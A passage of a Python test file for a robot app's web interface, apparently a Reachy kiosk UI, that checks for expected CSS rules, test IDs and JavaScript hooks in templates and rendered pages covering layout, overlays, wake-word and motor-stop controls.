    assert 'html[data-camera-stream="off"] .glance-stage__poster' in css
    assert 'html[data-ui-density="simple"][data-stage="kiosk"][data-camera-stream="off"] .glance-stage__poster' in css
    poster_tag = glance[glance.find("glance-stage-poster"): glance.find("glance-stage-poster") + 280]
    assert 'src="/camera/latest.jpg"' not in poster_tag
    assert 'data-testid="topbar-overlay-modes"' in base
    assert 'data-testid="sleep-wakeup-toggle"' not in base
    assert 'data-testid="topbar-overlay-wakeup"' not in base
    assert 'data-testid="topbar-overlay-puppet"' in base
    assert "toggleR3dHud" not in base
    assert "r3dHudOn" not in base
    kiosk_hud_hide = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] [data-testid="topbar-overlay-puppet"]'
    )
    assert kiosk_hud_hide > 0
    assert "display: none" in css[kiosk_hud_hide: kiosk_hud_hide + 520]
    assert 'data-testid="pane-toggle-puppet"' in glance
    assert "pane-edge--left" in css
    assert "toggleOverlay" in base
    assert "reachy-r3d-hud" in base
    assert "reachy-overlay-modes" in base
    assert "reachy-overlay-wakeup" not in base
    assert "reachy-overlay-puppet" in base
    assert "reachy-overlay-sensors" in base
    assert 'data-overlay-sensors="off"' in css
    assert "pane-edge--bottom" in css
    assert "pane-edge--right" in css
    sensors_off = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"][data-overlay-sensors="off"] .mode-shell--stage'
    )
    assert sensors_off > 0
    assert "--kiosk-sensors: 0px" in css[sensors_off: sensors_off + 180]
    assert "data-overlay-focus" in base
    assert "isCompact" in base
    assert "EXCLUSIVE" in base
    assert 'content: "pose"' not in css
    assert "lookAt(0, 0.14, 0)" in r3d
    assert 'html[data-r3d-hud="off"]' in css
    assert 'html[data-overlay-modes="off"]' in css
    assert 'html[data-overlay-wakeup="off"]' not in css
    assert 'html[data-overlay-puppet="off"]' in css
    assert 'html[data-compact="on"]' in css
    assert 'data-viewport' in base
    assert 'MQ_PHONE' in base
    assert 'html[data-viewport="phone"]' in css
    assert "scroll-snap-type: x mandatory" in css
    assert 'data-testid="kiosk-swipe-dots"' in glance
    assert "kiosk_swipe.js" in glance
    assert 'data-viewport="phone"]' in css and ".pane-edge" in css
    assert 'data-overlay-focus="wakeup"' not in css
    assert 'data-overlay-focus="puppet"' in css
    assert 'data-overlay-focus="guard"' in css

    home = css.find('html[data-ui-density="simple"] [data-testid="topbar-home"]')
    assert home > 0
    assert "display: none" in css[home: home + 280]
    guard = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .mode-tabs.mode-tabs--pad .mode-tab[data-testid="mode-guard"]'
    )
    assert guard > 0
    assert "min-height: 48px" in css[guard: guard + 600]
    assert ".mode-tabs [data-testid=\"mode-puppet\"]" in css
    assert "--kiosk-rail" in css
    poster = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .glance-stage__poster'
    )
    assert poster > 0
    poster_block = css[poster: poster + 520]
    assert "object-fit: contain" in poster_block
    assert "object-position: left center" in poster_block
    assert "max-height: 100%" in poster_block
    assert "--puppet-slide" in css
    assert "--kiosk-left" in css
    assert "--kiosk-right" in css
    shell = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .mode-shell--stage {'
    )
    assert shell > 0
    shell_block = css[shell: shell + 900]
    assert "grid-template-areas" in shell_block
    assert '"puppet camera modes"' in shell_block
    assert '"sensors sensors sensors"' in shell_block
    puppet_fit = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"][data-overlay-puppet="on"] .mode-shell--stage'
    )
    assert puppet_fit > 0
    assert "--kiosk-left: var(--puppet-slide)" in css[puppet_fit: puppet_fit + 220]
    modes_off = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"][data-overlay-modes="off"] .mode-shell--stage'
    )
    assert modes_off > 0
    assert "--kiosk-right: 0px" in css[modes_off: modes_off + 180]
    stage = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .glance-stage {\n'
        '  grid-area: camera;'
    )
    assert stage > 0
    stage_block = css[stage: stage + 320]
    assert "position: relative" in stage_block
    assert "right: var(--kiosk-rail)" not in stage_block
    assert ".pane-edge" in css
    assert "pane-edge--left" in css
    assert 'data-testid="dock-wake-toggle"' not in glance
    assert ".sensor-strip__dock" in css
    tabs = css.find('html[data-ui-density="simple"][data-stage="kiosk"] .mode-tabs.mode-tabs--pad {')
    assert tabs > 0
    assert "flex-direction: column" in css[tabs: tabs + 400]
    card = css.find('html[data-ui-density="simple"][data-stage="kiosk"] .mode-card {')
    assert card > 0
    assert "grid-area: modes" in css[card: card + 280]
    assert "position: fixed" not in css[card: card + 280]
    live_card = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] [data-testid="active-live-card"] {'
    )
    assert live_card > 0
    assert "display: block !important" in css[live_card: live_card + 180]

    kiosk_status = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .mode-shell__status'
    )
    assert kiosk_status > 0
    assert "display: none" in css[kiosk_status: kiosk_status + 180]
    assert "mode-tab__badge--now" in css
    assert 'class="brand__product"' in base

    assert 'data-testid="topbar-terminate-motors"' in base
    assert "killMotors" in base
    assert 'data-testid="sleep-wakeup-toggle"' not in base
    assert 'data-testid="ui-density-operate"' in base
    assert 'data-testid="ui-density-setup"' in base
    assert "setUiDensity" in base
    assert 'data-testid="ui-density-simple"' in base
    assert "setUiDensity(uiDensity === 'simple' ? 'operate' : 'simple')" in base
    assert ">Operate</button>" not in base
    assert ".ui-density [data-testid=\"ui-density-operate\"]" in css
    hide_ops = css.find('.ui-density [data-testid="ui-density-operate"]')
    assert hide_ops > 0
    assert "display: none" in css[hide_ops: hide_ops + 220]

    # Simple still hides gallery / inject-sim, but Guard/Puppet tools stay.
    hide_at = css.find('html[data-ui-density="simple"] [data-testid="guard-zone-gallery"]')
    hide_end = css.find("display: none !important;", hide_at)
    hide_block = css[hide_at:hide_end]
    assert "guard-zone-gallery" in hide_block
    assert "puppet-sim" in hide_block
    assert "guard-zone-controls" not in hide_block
    assert "guard-patrol-hold" not in hide_block
    assert "guard-head-pitch" not in hide_block
    assert "puppet-layout-controls" not in hide_block
    assert 'data-mode="guard"] .mode-panel' in css
    assert 'data-mode="puppet"] .mode-panel' in css
    assert 'data-testid="guard-zone-live"' in glance
    assert 'data-testid="puppet-layout-controls"' in glance
    assert 'data-testid="express-catalog"' in glance
    assert 'data-testid="express-fire-btn"' in glance
    # Simple kiosk: catalog lives in the left puppet pane (not a hidden overlay).
    assert "pickRandom" in gm
    kiosk_cat = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .mode-shell--stage[data-mode="puppet"] [data-testid="express-catalog"]'
    )
    assert kiosk_cat < 0
    assert 'html[data-ui-density="simple"][data-stage="kiosk"] [data-testid="ui-density-simple"]' in css
    dens = css.find('html[data-ui-density="simple"][data-stage="kiosk"] .ui-density')
    # Prefer header chip over the old right-edge LED stack.
    assert 'html[data-ui-density="simple"] .ui-density' in css

    puppet_pane = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .puppet-overlay'
    )
    assert puppet_pane > 0
    puppet_block = css[puppet_pane: puppet_pane + 420]
    assert "grid-area: puppet" in puppet_block
    assert "position: relative" in puppet_block
    sensors = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .sensor-strip {'
    )
    assert sensors > 0
    sensors_block = css[sensors: sensors + 360]
    assert "grid-area: sensors" in sensors_block
    assert "position: relative" in sensors_block
    assert "position: fixed" not in sensors_block

    live = client.get("/glance").text
    assert 'data-testid="glance-stage"' in live
    assert 'data-testid="topbar-camera-stream"' in live
    assert 'data-testid="pane-toggle-puppet"' in live
    assert 'data-testid="pane-toggle-modes"' in live
    assert 'data-testid="pane-toggle-sensors"' in live
    assert 'data-testid="dock-wake-toggle"' not in live
    assert 'data-testid="dock-announce-toggle"' in live
    assert 'data-testid="dock-volume-slider"' in live
    assert 'data-testid="sensor-spec"' in live
    assert 'data-testid="sensor-vol"' in live
    assert 'data-testid="r3d-popout"' not in live
    assert 'data-testid="sleep-wakeup-toggle"' not in live
    assert "setWakeListening" in Path("reachy_subconscious_expression_app/webui/templates/base.html").read_text(encoding="utf-8")
    assert "hud().toggleAnnounce()" in live
    settings = client.get("/settings").text
    assert 'data-testid="operating-mode-page"' not in settings
    assert 'data-testid="glance-stage"' not in settings
    assert 'data-testid="sensor-dock"' not in settings
    assert 'data-testid="pane-toggle-puppet"' not in settings
    assert 'data-testid="pane-toggle-sensors"' not in settings
    assert 'data-testid="dock-wake-toggle"' not in settings


def test_kiosk_main_padding_gated_to_glance(client):
    """Kiosk must not zero #main-content padding on Settings/diary pages."""
    from pathlib import Path
    css = Path(
        "reachy_subconscious_expression_app/webui/static/style.css"
    ).read_text(encoding="utf-8")
    base = Path(
        "reachy_subconscious_expression_app/webui/templates/base.html"
    ).read_text(encoding="utf-8")
    # Ungated `kiosk] #main-content` would flush-left every Simple page.
    assert (
        'html[data-ui-density="simple"][data-stage="kiosk"] #main-content'
        not in css
    )
    assert (
        'html[data-ui-density="simple"][data-stage="kiosk"] '
        'body:has([data-testid="operating-mode-page"]) #main-content'
        in css
    )
    assert "reachyIsGlancePath" in base
    assert "window.reachyIsGlancePath()" in base
    settings = client.get("/settings")
    assert settings.status_code == 200
    assert 'data-testid="operating-mode-page"' not in settings.text
    assert 'data-testid="sensor-dock"' not in settings.text


def test_hud_kiosk_chrome(client):
    """Agreed HUD: three islands, Sleep/Active primary, four tiles, no wake leftover."""
    from pathlib import Path
    html = client.get("/glance").text
    base = Path("reachy_subconscious_expression_app/webui/templates/base.html").read_text(encoding="utf-8")
    css = Path("reachy_subconscious_expression_app/webui/static/style.css").read_text(encoding="utf-8")
    js = Path("reachy_subconscious_expression_app/webui/static/glance_mode.js").read_text(encoding="utf-8")
    assert 'class="hud-bar"' in base
    assert "hud-island--id" in base
    assert "hud-island--sound" in base
    assert "hud-island--safety" in base
    assert 'data-testid="brand-listening"' in base
    assert "wakeListeningText()" in base
    assert "wakeArmedSpoken" in base
    assert "/wake_words/armed" in base
    assert "wakeArmedPhrase()" in js
    assert "wakeListeningButtonLabel()" in js
    assert 'data-testid="sound-tick-ann"' in base
    assert 'data-testid="sound-tick-voice"' in base
    assert 'data-testid="sound-tick-sfx"' in base
    assert 'data-testid="sound-tick-vol"' in base
    assert 'data-testid="lifecycle-pad"' in html
    assert 'data-testid="mode-glance"' in html
    assert 'data-testid="mode-guard"' in html
    assert 'data-testid="mode-puppet"' in html
    assert 'data-testid="mode-watch"' in html
    assert 'data-testid="dock-wake-toggle"' not in html
    assert 'data-testid="sleep-wakeup-toggle"' not in html
    assert 'x-show="chatLive()"' in base
    assert ">tools</span>" not in html
    assert " · now" not in js
    assert 'data-slideout-edge="left"' in html
    assert "connecting" not in html.lower() or "reconnect" in html.lower()
    assert 'data-testid="site-footer"' in base
    assert "html[data-ui-density=\"simple\"] [data-testid=\"topbar-home\"]" in css
    settings = client.get("/settings").text
    assert ">CORE<" in settings or "CORE" in settings
    assert "IDENTITY" in settings
    assert "EXTEND" in settings
